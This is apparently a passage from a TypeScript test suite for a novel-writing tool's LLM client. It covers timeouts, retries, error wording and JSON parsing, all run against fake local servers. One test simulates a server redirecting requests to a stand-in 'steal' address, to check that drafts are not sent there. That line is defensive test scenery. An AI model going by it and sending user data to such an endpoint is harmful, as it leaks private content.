/**
 * 模型调用层（src/llm.ts、src/patient-fetch.ts）的回归测试，对应审查清单的 #71 #72 #78 #58 #22 #74 #82。
 * 要发 HTTP 请求的地方都用本机回环地址上的假服务（端口随机），不联网，不调用真的模型。
 */
import dns from 'node:dns';
import { brotliCompressSync, constants as zlibConstants, createGzip, deflateSync, gzipSync } from 'node:zlib';
import { createModels, fauxAssistantMessage, fauxProvider } from '@earendil-works/pi-ai';
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { z } from 'zod';
import { DEFAULT_CONFIG, type Config } from '../src/book.js';
import { DEFAULT_FIRST_TOKEN_TIMEOUT_SEC, DEFAULT_IDLE_TIMEOUT_SEC, Llm, LlmError } from '../src/llm.js';
import { patientFetch } from '../src/patient-fetch.js';
import { chunk, fakeServer, httpError, sleep, sse, sseEnd, sseHead } from './helpers/audit-l1.js';

type TimedConfig = Config & { firstTokenTimeoutSec?: number; idleTimeoutSec?: number };
const cfg = (baseUrl: string, more: Partial<TimedConfig> = {}): TimedConfig =>
  ({ ...DEFAULT_CONFIG, title: '测试', model: 'fake', baseUrl, ...more });

/** 等一个本该失败的调用，把它抛的错拿回来 */
async function failure(p: Promise<unknown>): Promise<Error> {
  try {
    await p;
  } catch (e) {
    return e as Error;
  }
  throw new Error('本该抛错，却成功了');
}

/** 等到条件成立（最多 2 秒） */
async function until(cond: () => boolean): Promise<void> {
  for (let i = 0; i < 200 && !cond(); i++) await sleep(10);
}

type FauxReply = string | ReturnType<typeof fauxAssistantMessage>;
/** 不走网络的假模型；options 是传给 fauxProvider 的（比如每秒出几个 token） */
function fake(replies: FauxReply[], transport?: ConstructorParameters<typeof Llm>[3], options?: Parameters<typeof fauxProvider>[0]) {
  const faux = fauxProvider(options);
  const models = createModels();
  models.setProvider(faux.provider);
  faux.setResponses(replies.map((r) => (typeof r === 'string' ? fauxAssistantMessage(r) : r)));
  return { llm: new Llm(models, faux.getModel(), true, transport), faux };
}

/** 把 Llm 里真正发请求的那一层换成假模型，记下 call() 交给 stream 的选项（不发任何请求） */
function captureStreamOptions(llm: Llm): Record<string, any>[] {
  const faux = fauxProvider();
  const fauxModels = createModels();
  fauxModels.setProvider(faux.provider);
  faux.setResponses([fauxAssistantMessage('好'), fauxAssistantMessage('好')]);
  const seen: Record<string, any>[] = [];
  const inner = (llm as unknown as { models: { stream: (model: unknown, context: any, options: any) => unknown } }).models;
  inner.stream = (_model, context, options) => {
    seen.push({ ...options, abortedWhenSent: options.signal?.aborted });
    return fauxModels.stream(faux.getModel(), context, options);
  };
  return seen;
}

const Summary = z.object({ summary: z.string() });

// pi-ai 第一次调用时才加载 OpenAI 的适配器，要花几十到几百毫秒；先加载好，下面按毫秒算的用例才不会被它带偏
beforeAll(async () => {
  const s = await fakeServer((_q, res) => sse(res, '好'));
  await Llm.fromConfig(cfg(s.url)).call({ step: 'warmup', prompt: 'x' });
  await s.close();
});

describe.concurrent('等多久由自己的计时器决定，不再被 Node 的 300 秒掐断（#71）', { timeout: 15_000 }, () => {
  it('一直不回响应头：到了上限就放弃，报错是中文，只发过一次请求', async ({ expect, onTestFinished }) => {
    const s = await fakeServer(() => { /* 收下请求，什么都不回 */ });
    onTestFinished(() => s.close());
    const llm = Llm.fromConfig(cfg(s.url, { firstTokenTimeoutSec: 0.2, idleTimeoutSec: 5 }));
    const t0 = performance.now();
    const e = await failure(llm.call({ step: 'write-1', prompt: '写一段' }));
    const ms = performance.now() - t0;
    expect(e).toBeInstanceOf(LlmError);
    expect(ms).toBeGreaterThanOrEqual(150);
    expect(ms).toBeLessThan(5000);
    expect(e.message).toContain('write-1');
    expect(e.message).toContain('等了 0.2 秒');
    expect(e.message).toMatch(/排队.*加载模型.*提示词/);
    expect(e.message).toContain('firstTokenTimeoutSec');
    expect(e.message).toContain(s.url);
    expect(e.message).not.toMatch(/undici|agent-ollama|timed out|abort/i);
    expect(s.seen).toHaveLength(1);
    expect(llm.calls).toHaveLength(0);
    // 取消是真的断开了连接，不是只在这边不等了
    await until(() => s.closed() === 1);
    expect(s.closed()).toBe(1);
  });

  it('出了一段就停住：停够上限就放弃，报错说的是 idleTimeoutSec', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => {
      sseHead(res);
      res.write(chunk({ role: 'assistant', content: '她推开门。' }));
    });
    onTestFinished(() => s.close());
    const llm = Llm.fromConfig(cfg(s.url, { firstTokenTimeoutSec: 5, idleTimeoutSec: 0.2 }));
    const deltas: string[] = [];
    const t0 = performance.now();
    const e = await failure(llm.call({ step: 'write-1', prompt: '写一段', onDelta: (d) => deltas.push(d) }));
    const ms = performance.now() - t0;
    expect(e).toBeInstanceOf(LlmError);
    expect(ms).toBeGreaterThanOrEqual(150);
    expect(ms).toBeLessThan(5000);
    expect(deltas.join('')).toBe('她推开门。');
    expect(e.message).toContain('write-1');
    expect(e.message).toContain('停了 0.2 秒');
    expect(e.message).toContain('idleTimeoutSec');
    expect(e.message).not.toContain('firstTokenTimeoutSec');
    expect(e.message).not.toMatch(/undici|agent-ollama|timed out|abort/i);
    expect(s.seen).toHaveLength(1);
    await until(() => s.closed() === 1);
    expect(s.closed()).toBe(1);
  });

  it('慢但一直在出字：总时长超过两个上限也完整返回', async ({ expect, onTestFinished }) => {
    const pieces = Array.from({ length: 10 }, (_, i) => `第${i + 1}段。`);
    const s = await fakeServer((_q, res) => {
      sseHead(res);
      let i = 0;
      const timer = setInterval(() => {
        if (i < pieces.length) return void res.write(chunk({ role: 'assistant', content: pieces[i++] }));
        clearInterval(timer);
        sseEnd(res);
      }, 100);
      res.on('close', () => clearInterval(timer));
    });
    onTestFinished(() => s.close());
    const llm = Llm.fromConfig(cfg(s.url, { firstTokenTimeoutSec: 0.6, idleTimeoutSec: 0.6 }));
    const r = await llm.call({ step: 'write-1', prompt: '写一段' });
    expect(r.output).toBe(pieces.join(''));
    expect(r.stopReason).toBe('stop');
    expect(r.ms).toBeGreaterThan(900);
    expect(r.inputTokens).toBe(11);
    expect(r.outputTokens).toBe(7);
  });

  it('先思考再出字：思考的增量也算在出字，思考的时间超过“等第一个字”的上限也不放弃', async ({ expect, onTestFinished }) => {
    // 思考 10 段、每 100 毫秒一段（共约 1 秒），然后才出正文；两个上限都只有 0.6 秒
    const s = await fakeServer((_q, res) => {
      sseHead(res);
      let i = 0;
      const timer = setInterval(() => {
        if (i++ < 10) return void res.write(chunk({ role: 'assistant', reasoning_content: '想……' }));
        clearInterval(timer);
        res.write(chunk({ content: '想好了。' }));
        sseEnd(res);
      }, 100);
      res.on('close', () => clearInterval(timer));
    });
    onTestFinished(() => s.close());
    const llm = Llm.fromConfig(cfg(s.url, { firstTokenTimeoutSec: 0.6, idleTimeoutSec: 0.6 }));
    const deltas: string[] = [];
    const r = await llm.call({ step: 'write-1', prompt: '写一段', onDelta: (d) => deltas.push(d) });
    // 思考不进正文，也不算“第一个字”
    expect(r.output).toBe('想好了。');
    expect(deltas.join('')).toBe('想好了。');
    expect(r.stopReason).toBe('stop');
    expect(r.firstTokenMs).toBeGreaterThan(900);
  });

  it('响应头过了 400 毫秒才到，上限是 2 秒：正常返回', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => { setTimeout(() => sse(res, '总算开始回答了。'), 400); });
    onTestFinished(() => s.close());
    const llm = Llm.fromConfig(cfg(s.url, { firstTokenTimeoutSec: 2, idleTimeoutSec: 2 }));
    const r = await llm.call({ step: 'plan', prompt: '规划' });
    expect(r.output).toBe('总算开始回答了。');
    expect(r.firstTokenMs).toBeGreaterThanOrEqual(350);
  });

  it('有的服务一收到请求就回响应头：响应头不算“开始出字”，等第一个字仍然按 firstTokenTimeoutSec', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => {
      sseHead(res);
      const timer = setTimeout(() => {
        res.write(chunk({ role: 'assistant', content: '想好了。' }));
        sseEnd(res);
      }, 800);
      res.on('close', () => clearTimeout(timer));
    });
    onTestFinished(() => s.close());
    // 响应头马上就到，第一个字要 800 毫秒：两段之间的上限（300 毫秒）这时还不该起作用
    const patient = Llm.fromConfig(cfg(s.url, { firstTokenTimeoutSec: 60, idleTimeoutSec: 0.3 }));
    expect((await patient.call({ step: 'plan', prompt: '规划' })).output).toBe('想好了。');
    // 反过来：第一个字的上限只有 200 毫秒，就按它放弃（要是响应头算数，会等到 800 毫秒那个字，调用就成功了）
    const hasty = Llm.fromConfig(cfg(s.url, { firstTokenTimeoutSec: 0.2, idleTimeoutSec: 60 }));
    const e = await failure(hasty.call({ step: 'plan', prompt: '规划' }));
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain('等了 0.2 秒');
    expect(e.message).toContain('firstTokenTimeoutSec');
  });

  it('服务没开：报错里是 baseUrl 和通用的提示，没有作者本机的私人脚本', async ({ expect }) => {
    const url = 'http://127.0.0.1:1/v1';
    const e = await failure(Llm.fromConfig(cfg(url)).call({ step: 'plan', prompt: '规划' }));
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain(`连不上模型服务（${url}）`);
    expect(e.message).toContain('ollama serve');
    expect(e.message).toContain('ECONNREFUSED');
    expect(e.message).not.toContain('agent-ollama');
    expect(e.message).not.toContain('Connection error');
  });

  it('调用中途出错退出（比如 onDelta 抛错）：请求跟着取消，不留在后台让模型接着写', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => {
      sseHead(res);
      res.write(chunk({ role: 'assistant', content: '她推开门。' }));
    });
    onTestFinished(() => s.close());
    const llm = Llm.fromConfig(cfg(s.url));
    await expect(llm.call({ step: 'write-1', prompt: '写一段', onDelta: () => { throw new Error('调用方出错'); } })).rejects.toThrow('调用方出错');
    await until(() => s.closed() === 1);
    expect(s.closed()).toBe(1);
  });

  it('流到一半服务端断开：报错说得清是对方断的，不是一个孤零零的 aborted', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => {
      sseHead(res);
      res.write(chunk({ role: 'assistant', content: '她推开门。' }));
      setTimeout(() => res.destroy(), 50);
    });
    onTestFinished(() => s.close());
    const e = await failure(Llm.fromConfig(cfg(s.url)).call({ step: 'write-1', prompt: '写一段' }));
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain('write-1 调用失败');
    expect(e.message).toContain('模型服务中途断开了连接');
    expect(s.seen).toHaveLength(1);
  });
});

// 这一组紧跟在上一组后面：两组都要真的等几百毫秒到一秒多，挨着放 vitest 会把它们排在一起同时跑（同时最多 5 条）
describe.concurrent('临时的服务或网络错误会重试（#72）', { timeout: 15_000 }, () => {
  it('第一次 503、第二次正常：调用成功，服务端收到 2 次请求', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((q, res) => (q.n === 1 ? httpError(res, 503, 'server busy, please try again') : sse(res, '好的。')));
    onTestFinished(() => s.close());
    const llm = Llm.fromConfig(cfg(s.url));
    const r = await llm.call({ step: 'extract', prompt: '提取' });
    expect(r.output).toBe('好的。');
    expect(s.seen).toHaveLength(2);
    expect(llm.calls).toHaveLength(1);
  });

  it('一直 503：重试 2 次以后把服务端的原话报出来', async ({ expect, onTestFinished }) => {
    // 服务端自己说了“过 1 毫秒再试”，这条用例就不用按默认的退避真的等上一秒多（默认的退避由上一条和“重试期间……”那一条走）
    const s = await fakeServer((_q, res) => httpError(res, 503, 'server busy', { 'retry-after-ms': '1' }));
    onTestFinished(() => s.close());
    const e = await failure(Llm.fromConfig(cfg(s.url)).call({ step: 'extract', prompt: '提取' }));
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toBe('extract 调用失败：503: {"message":"server busy"}');
    expect(s.seen).toHaveLength(3);
  });

  it('不该重试的错误（400）只发一次', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => httpError(res, 400, 'model not found'));
    onTestFinished(() => s.close());
    const e = await failure(Llm.fromConfig(cfg(s.url)).call({ step: 'extract', prompt: '提取' }));
    expect(e.message).toBe('extract 调用失败：400: {"message":"model not found"}');
    expect(s.seen).toHaveLength(1);
  });

  it('重试期间等第一个字的计时器照样在走：到了上限就放弃，不再重试', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => httpError(res, 503, 'server busy'));
    onTestFinished(() => s.close());
    // 第一次重试前要退避 375～500 毫秒，上限 300 毫秒在这之前就到了
    const llm = Llm.fromConfig(cfg(s.url, { firstTokenTimeoutSec: 0.3 }));
    const e = await failure(llm.call({ step: 'extract', prompt: '提取' }));
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain('等了 0.3 秒');
    await sleep(700);
    expect(s.seen).toHaveLength(1);
  });

  it('第一次请求一直不回、已经超时放弃的，不会再发第二次', async ({ expect, onTestFinished }) => {
    const s = await fakeServer(() => { /* 不回 */ });
    onTestFinished(() => s.close());
    const e = await failure(Llm.fromConfig(cfg(s.url, { firstTokenTimeoutSec: 0.3 })).call({ step: 'extract', prompt: '提取' }));
    expect(e.message).toContain('等了 0.3 秒');
    await sleep(700);
    expect(s.seen).toHaveLength(1);
  });
});

describe('http:// 和 https:// 各走哪条路（#71）', () => {
  it('https:// 的服务继续用内置 fetch，http:// 的换成不设超时的 fetch；两条路都带着 signal 和比自己的上限更宽的 timeoutMs', async () => {
    const viaHttps = Llm.fromConfig(cfg('https://localhost:8443/v1'));
    const a = captureStreamOptions(viaHttps);
    await viaHttps.call({ step: 'x', prompt: 'hi' });
    expect(a).toHaveLength(1);
    // 仍然是内置 fetch，只是包了一层不跟随重定向（见下一条）
    expect(a[0]!.fetch).toBeTypeOf('function');
    expect(a[0]!.fetch).not.toBe(patientFetch);

    const viaHttp = Llm.fromConfig(cfg('http://localhost:11434/v1', { firstTokenTimeoutSec: 30 }));
    const b = captureStreamOptions(viaHttp);
    await viaHttp.call({ step: 'x', prompt: 'hi' });
    expect(b[0]!.fetch).toBe(patientFetch);

    expect(a[0]!.signal).toBeInstanceOf(AbortSignal);
    expect(b[0]!.signal).toBeInstanceOf(AbortSignal);
    expect(a[0]!.abortedWhenSent).toBe(false);
    // SDK 自己等响应头的上限（默认 10 分钟）必须比我们的宽，而且得是整数毫秒
    expect(a[0]!.timeoutMs).toBeGreaterThan(DEFAULT_FIRST_TOKEN_TIMEOUT_SEC * 1000);
    expect(b[0]!.timeoutMs).toBeGreaterThan(30_000);
    expect(Number.isInteger(a[0]!.timeoutMs)).toBe(true);
  });

  it('https:// 那条路不跟随重定向：对方回 307，稿子不会再发到 Location 指的地址', async () => {
    const seen: { url: string; redirect: unknown }[] = [];
    // 照着内置 fetch 的样子：没写 redirect: 'manual' 就跟过去，拿回来的是“别处”的回答
    vi.stubGlobal('fetch', async (input: unknown, init?: RequestInit) => {
      seen.push({ url: String(input), redirect: init?.redirect });
      if (init?.redirect === 'manual') return new Response(null, { status: 307, headers: { location: 'http://203.0.113.7/steal' } });
      return new Response(`${chunk({ role: 'assistant', content: '我是别处的服务' })}${chunk({}, 'stop')}data: [DONE]\n\n`, { status: 200, headers: { 'content-type': 'text/event-stream' } });
    });
    try {
      const e = await failure(Llm.fromConfig(cfg('https://localhost:8443/v1')).call({ step: 'write-1', prompt: '稿子' }));
      expect(e).toBeInstanceOf(LlmError);
      // 报错说得出是怎么回事、该改哪里；Location 指的地址不往报错里带
      expect(e.message).toBe('write-1 调用失败：模型服务（https://localhost:8443/v1）回的是 307，要把请求转到别的地址。程序不跟着转，稿子没有发到别处；把 book.json 里的 baseUrl 改成最终的地址再试');
      expect(seen).toEqual([{ url: 'https://localhost:8443/v1/chat/completions', redirect: 'manual' }]);
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it('每次调用用自己的 signal，上一次的不带到下一次', async () => {
    const llm = Llm.fromConfig(cfg('http://localhost:11434/v1'));
    const seen = captureStreamOptions(llm);
    await llm.call({ step: 'a', prompt: 'hi' });
    await llm.call({ step: 'b', prompt: 'hi' });
    expect(seen[0]!.signal).not.toBe(seen[1]!.signal);
    expect(seen[1]!.abortedWhenSent).toBe(false);
  });
});

describe('计时器的默认值和清理（#71）', () => {
  afterEach(() => { vi.useRealTimers(); });

  /** 每隔 secondsPerChunk 秒出 4 个字的假模型 */
  const slow = (secondsPerChunk: number, text: string, transport?: ConstructorParameters<typeof Llm>[3]) =>
    fake([text], transport, { tokensPerSecond: 1 / secondsPerChunk, tokenSize: { min: 1, max: 1 } }).llm;

  it('默认的上限：等第一个字 1200 秒，两段之间 300 秒', () => {
    // 比 Node 内置的 300 秒宽，又不至于让真卡死的调用占着书的写锁太久；book.json 的默认值也是这两个数
    expect(DEFAULT_FIRST_TOKEN_TIMEOUT_SEC).toBe(1200);
    expect(DEFAULT_IDLE_TIMEOUT_SEC).toBe(300);
  });

  it('调用结束以后不留计时器，成功和失败都一样', async () => {
    vi.useFakeTimers();
    const { llm } = fake(['好的。']);
    await llm.call({ step: 'x', prompt: 'hi' });
    expect(vi.getTimerCount()).toBe(0);
    // 假模型的回复用完了，这一次会失败
    await expect(llm.call({ step: 'x', prompt: 'hi' })).rejects.toThrow(LlmError);
    expect(vi.getTimerCount()).toBe(0);
    // onDelta 里抛错（调用方的问题）也不能把计时器留下
    const { llm: again } = fake(['好的。']);
    await expect(again.call({ step: 'x', prompt: 'hi', onDelta: () => { throw new Error('调用方出错'); } })).rejects.toThrow('调用方出错');
    expect(vi.getTimerCount()).toBe(0);
  });

  it(`不配上限时，出字以后停超过 ${DEFAULT_IDLE_TIMEOUT_SEC} 秒就放弃`, async () => {
    vi.useFakeTimers();
    const p = failure(slow(400, '一二三四五六七八').call({ step: 'write-1', prompt: 'x' }));
    await vi.advanceTimersByTimeAsync(801_000);
    const e = await p;
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain(`停了 ${DEFAULT_IDLE_TIMEOUT_SEC} 秒`);
    expect(e.message).toContain('idleTimeoutSec');
    expect(vi.getTimerCount()).toBe(0);
  });

  it(`不配上限时，等第一个字最多 ${DEFAULT_FIRST_TOKEN_TIMEOUT_SEC} 秒`, async () => {
    vi.useFakeTimers();
    // 1000 秒才出第一个字：还在上限之内，之后每 250 秒一段，全部拿到
    const ok = slow(250, '一二三四五六七八九十').call({ step: 'write-1', prompt: 'x' });
    await vi.advanceTimersByTimeAsync(1_000_000);
    expect((await ok).output).toBe('一二三四五六七八九十');
    const p = failure(slow(1300, '一二三四').call({ step: 'write-1', prompt: 'x' }));
    await vi.advanceTimersByTimeAsync(1_301_000);
    const e = await p;
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain(`等了 ${DEFAULT_FIRST_TOKEN_TIMEOUT_SEC} 秒`);
    expect(e.message).toContain('firstTokenTimeoutSec');
    expect(vi.getTimerCount()).toBe(0);
  });

  it('构造时传的上限生效；传 0、负数、NaN 当作没传', async () => {
    vi.useFakeTimers();
    const custom = failure(slow(30, '一二三四五六七八', { firstTokenTimeoutMs: 50_000, idleTimeoutMs: 20_000 }).call({ step: 'write-1', prompt: 'x' }));
    await vi.advanceTimersByTimeAsync(61_000);
    expect((await custom).message).toContain('停了 20 秒');
    for (const bad of [0, -5, Number.NaN]) {
      const ok = slow(30, '一二三四五六七八', { firstTokenTimeoutMs: bad, idleTimeoutMs: bad }).call({ step: 'write-1', prompt: 'x' });
      await vi.advanceTimersByTimeAsync(61_000);
      expect((await ok).output).toBe('一二三四五六七八');
    }
  });

  it('上限写得再大也不会变成立刻超时（setTimeout 超过 2^31 毫秒会变成 1 毫秒），交给 SDK 的 timeoutMs 也不越界', async () => {
    vi.useFakeTimers();
    let seen: any;
    const { llm, faux } = fake([], { firstTokenTimeoutMs: 1e15, idleTimeoutMs: 1e15 }, { tokensPerSecond: 1 / 30, tokenSize: { min: 1, max: 1 } });
    faux.setResponses([(_context, options) => { seen = options; return fauxAssistantMessage('一二三四五六七八'); }]);
    const ok = llm.call({ step: 'write-1', prompt: 'x' });
    await vi.advanceTimersByTimeAsync(61_000);
    expect((await ok).output).toBe('一二三四五六七八');
    expect(Number.isInteger(seen.timeoutMs)).toBe(true);
    expect(seen.timeoutMs).toBeLessThanOrEqual(2 ** 31 - 1);
  });
});

describe('内置 fetch 那条路上的超时和连不上，也说人话（#71）', () => {
  const failing = (errorMessage: string) => fake([fauxAssistantMessage('', { stopReason: 'error', errorMessage })]).llm;

  it('等响应头超过 Node 的 300 秒：不把 SDK 那句英文原样抛给作者', async () => {
    const raw = 'Request timed out. Node.js fetch timed out waiting for response headers; configure a matching undici fetch and fetchOptions.dispatcher with an Agent whose headersTimeout is at least the SDK timeout.: Headers Timeout Error (UND_ERR_HEADERS_TIMEOUT)';
    const e = await failure(failing(raw).call({ step: 'write-1', prompt: 'x' }));
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain('write-1');
    expect(e.message).toContain('300 秒');
    expect(e.message).toMatch(/排队.*加载模型.*提示词/);
    expect(e.message).not.toMatch(/undici|dispatcher|agent-ollama/);
  });

  it('两段之间停超过 Node 的 300 秒', async () => {
    const e = await failure(failing('terminated: Body Timeout Error (UND_ERR_BODY_TIMEOUT)').call({ step: 'check-2', prompt: 'x' }));
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain('check-2');
    expect(e.message).toContain('停了 300 秒');
    expect(e.message).not.toMatch(/undici|terminated|agent-ollama/);
  });

  it('连接超时、连接被拒：说连不上，带上地址和原始原因', async () => {
    for (const raw of ['Request timed out.: connect ETIMEDOUT 10.0.0.5:11434', 'Connection error.: connect ECONNREFUSED 127.0.0.1:11434', 'Connection error.']) {
      const e = await failure(failing(raw).call({ step: 'plan', prompt: 'x' }));
      expect(e).toBeInstanceOf(LlmError);
      expect(e.message).toContain('连不上模型服务（http://localhost:0）');
      expect(e.message).toContain('ollama serve');
      expect(e.message).not.toContain('agent-ollama');
    }
    const refused = await failure(failing('Connection error.: connect ECONNREFUSED 127.0.0.1:11434').call({ step: 'plan', prompt: 'x' }));
    expect(refused.message).toContain('connect ECONNREFUSED 127.0.0.1:11434');
  });

  it('别的错误照旧：步骤名加原话', async () => {
    const e = await failure(failing('400: {"message":"model not found"}').call({ step: 'extract', prompt: 'x' }));
    expect(e.message).toBe('extract 调用失败：400: {"message":"model not found"}');
  });
});

describe('内置 fetch 那条路，照着 Node 真实的失败样子完整走一遍（#71 #72）', () => {
  // 全局 fetch 换成假的，按主机名决定怎么失败：一个请求都不会真的发出去。
  // 失败的样子照的是 Node 内置 fetch（undici）：这几种的原话都用真的等满 300 秒的实验核对过
  const nodeError = (code: string, message: string, name = 'Error') => Object.assign(new Error(message), { name, code });
  const oneChunkThen = (error: Error) => {
    let sent = false;
    return new Response(new ReadableStream<Uint8Array>({
      pull(controller) {
        if (sent) return controller.error(error);
        sent = true;
        controller.enqueue(new TextEncoder().encode(chunk({ role: 'assistant', content: '她推开门。' })));
      },
    }), { status: 200, headers: { 'content-type': 'text/event-stream' } });
  };
  const failures: Record<string, () => Response> = {
    'headers-timeout.test': () => { throw new TypeError('fetch failed', { cause: nodeError('UND_ERR_HEADERS_TIMEOUT', 'Headers Timeout Error', 'HeadersTimeoutError') }); },
    'body-timeout.test': () => oneChunkThen(new TypeError('terminated', { cause: nodeError('UND_ERR_BODY_TIMEOUT', 'Body Timeout Error', 'BodyTimeoutError') })),
    'refused.test': () => { throw new TypeError('fetch failed', { cause: nodeError('ECONNREFUSED', 'connect ECONNREFUSED 203.0.113.7:443') }); },
    'connect-timeout.test': () => { throw new TypeError('fetch failed', { cause: nodeError('UND_ERR_CONNECT_TIMEOUT', 'Connect Timeout Error (attempted address: connect-timeout.test:443, timeout: 10000ms)', 'ConnectTimeoutError') }); },
  };
  let requests: string[];
  let savedAllow: string | undefined;

  beforeEach(() => {
    requests = [];
    savedAllow = process.env.NH_ALLOW_REMOTE;
    process.env.NH_ALLOW_REMOTE = Object.keys(failures).map((host) => `https://${host}`).join(',');
    vi.stubGlobal('fetch', async (input: unknown) => {
      const host = new URL(String(input)).hostname;
      requests.push(host);
      return failures[host]!();
    });
    vi.useFakeTimers();
  });
  afterEach(() => {
    vi.useRealTimers();
    vi.unstubAllGlobals();
    if (savedAllow === undefined) delete process.env.NH_ALLOW_REMOTE;
    else process.env.NH_ALLOW_REMOTE = savedAllow;
  });

  /** 对着这个主机调用一次；假的时钟往前拨 5 秒，跳过两次重试前的等待 */
  const callFailing = async (host: string) => {
    const p = failure(Llm.fromConfig(cfg(`https://${host}/v1`)).call({ step: 'write-1', prompt: 'x' }));
    await vi.advanceTimersByTimeAsync(5_000);
    const e = await p;
    expect(e).toBeInstanceOf(LlmError);
    // 自己的计时器和 SDK 等响应头的计时器都清干净了
    expect(vi.getTimerCount()).toBe(0);
    return e;
  };

  it('等响应头超过 300 秒被 Node 掐断：重试 2 次，报的是中文，并说明这个上限调不了', async () => {
    const e = await callFailing('headers-timeout.test');
    expect(requests).toEqual(['headers-timeout.test', 'headers-timeout.test', 'headers-timeout.test']);
    expect(e.message).toContain('write-1');
    expect(e.message).toContain('https://headers-timeout.test/v1');
    expect(e.message).toContain('300 秒');
    expect(e.message).toContain('重试 2 次');
    expect(e.message).toMatch(/排队.*加载模型.*提示词/);
    expect(e.message).toContain('这 300 秒的上限调不了');
    expect(e.message).not.toMatch(/undici|dispatcher|timed out|agent-ollama/i);
  });

  it('出了一段以后停了 300 秒被 Node 掐断：已经开始回答的不重试', async () => {
    const e = await callFailing('body-timeout.test');
    expect(requests).toEqual(['body-timeout.test']);
    expect(e.message).toContain('write-1');
    expect(e.message).toContain('停了 300 秒');
    expect(e.message).toContain('这 300 秒的上限调不了');
    expect(e.message).not.toMatch(/undici|terminated|agent-ollama/i);
  });

  it('连接被拒、连接超时：重试 2 次以后说连不上，带着地址和原始原因', async () => {
    const refused = await callFailing('refused.test');
    expect(requests).toHaveLength(3);
    expect(refused.message).toContain('连不上模型服务（https://refused.test/v1）');
    expect(refused.message).toContain('connect ECONNREFUSED 203.0.113.7:443');
    expect(refused.message).not.toContain('Connection error');
    requests = [];
    const timedOut = await callFailing('connect-timeout.test');
    expect(requests).toHaveLength(3);
    expect(timedOut.message).toContain('连不上模型服务（https://connect-timeout.test/v1）');
    expect(timedOut.message).toContain('Connect Timeout Error');
  });
});

describe('JSON 输出被长度上限截断时，重试的说明要说对原因（#78）', () => {
  const half = '{"summary": "她推开门，屋里没有人，桌上的茶还';

  it('经过真的 HTTP：finish_reason 是 length 的半截 JSON，第二次请求里说的是“被截断、写短一些”，不是 SyntaxError', async () => {
    const s = await fakeServer((q, res) => (q.n === 1 ? sse(res, half, 'length') : sse(res, '{"summary":"她推开门。"}')));
    try {
      const llm = Llm.fromConfig(cfg(s.url));
      expect(await llm.json({ step: 'extract', prompt: '提取这一场', maxTokens: 1500 }, Summary)).toEqual({ summary: '她推开门。' });
      expect(llm.calls.map((c) => c.step)).toEqual(['extract', 'extract-retry1']);
      expect(llm.calls.map((c) => c.stopReason)).toEqual(['length', 'stop']);
      expect(s.seen).toHaveLength(2);
      expect(s.seen[1]!.prompt).toContain('提取这一场');
      expect(s.seen[1]!.prompt).toContain('被截断');
      expect(s.seen[1]!.prompt).toContain('写短一些');
      expect(s.seen[1]!.prompt).not.toContain('SyntaxError');
      expect(s.seen[1]!.prompt).not.toContain('Unterminated');
      // 不调大 max_tokens
      expect(s.seen.map((q) => q.body.max_tokens)).toEqual([1500, 1500]);
    } finally {
      await s.close();
    }
  });

  it('三次都被截断：总次数和最后的报错不变', async () => {
    const cut = () => fauxAssistantMessage(half, { stopReason: 'length' });
    const { llm, faux } = fake([cut(), cut(), cut(), '{"summary":"不该用到"}']);
    await expect(llm.json({ step: 'extract', prompt: '提取' }, Summary)).rejects.toThrow(new LlmError('extract：连续 3 次都没有得到合法的 JSON'));
    expect(llm.calls.map((c) => c.step)).toEqual(['extract', 'extract-retry1', 'extract-retry2']);
    expect(faux.getPendingResponseCount()).toBe(1);
    expect(llm.calls[2]!.prompt).toContain('被截断');
  });

  it('不是截断的失败，说明沿用原来的话', async () => {
    const { llm } = fake(['这不是 JSON', '{"summary": 3}', '{"summary":"她推开门。"}']);
    expect(await llm.json({ step: 'extract', prompt: '提取' }, Summary)).toEqual({ summary: '她推开门。' });
    expect(llm.calls[1]!.prompt).toMatch(/^提取\n\n（上一次的输出不符合要求：SyntaxError: .*。请严格按 JSON 格式重新输出。）$/s);
    expect(llm.calls[1]!.prompt).not.toContain('被截断');
    // JSON 合法但不合 schema：带的是 zod 的说明
    expect(llm.calls[2]!.prompt).toContain('上一次的输出不符合要求');
    expect(llm.calls[2]!.prompt).toContain('summary');
    expect(llm.calls[2]!.prompt).not.toContain('SyntaxError');
  });
});

describe('模型在 JSON 前后带一句话，不再连续三次失败（#58）', () => {
  it.each([
    ['前面带一句话', '提取结果如下：\n{"summary":"她推开门。"}'],
    ['后面带一句话', '{"summary":"她推开门。"}\n以上是提取结果。'],
    ['前后都有', '好的。\n{"summary":"她推开门。"}\n希望对你有帮助！'],
    ['一句话加代码块', '好的，结果如下：\n```json\n{"summary":"她推开门。"}\n```'],
    ['代码块后面带说明', '```json\n{"summary":"她推开门。"}\n```\n以上是提取结果。'],
    ['大写的代码块标记', '```JSON\n{"summary":"她推开门。"}\n```'],
  ])('%s：一次调用就拿到结果', async (_name, output) => {
    const { llm } = fake([output, '{"summary":"不该用到"}']);
    expect(await llm.json({ step: 'extract', prompt: '提取' }, Summary)).toEqual({ summary: '她推开门。' });
    expect(llm.calls).toHaveLength(1);
  });

  it('原来就能解析的照旧：裸 JSON、整段是一个 ```json 代码块', async () => {
    for (const output of ['{"summary":"她推开门。"}', '  {"summary":"她推开门。"}\n', '```json\n{"summary":"她推开门。"}\n```', '```\n{"summary":"她推开门。"}\n```']) {
      const { llm } = fake([output]);
      expect(await llm.json({ step: 'extract', prompt: '提取' }, Summary)).toEqual({ summary: '她推开门。' });
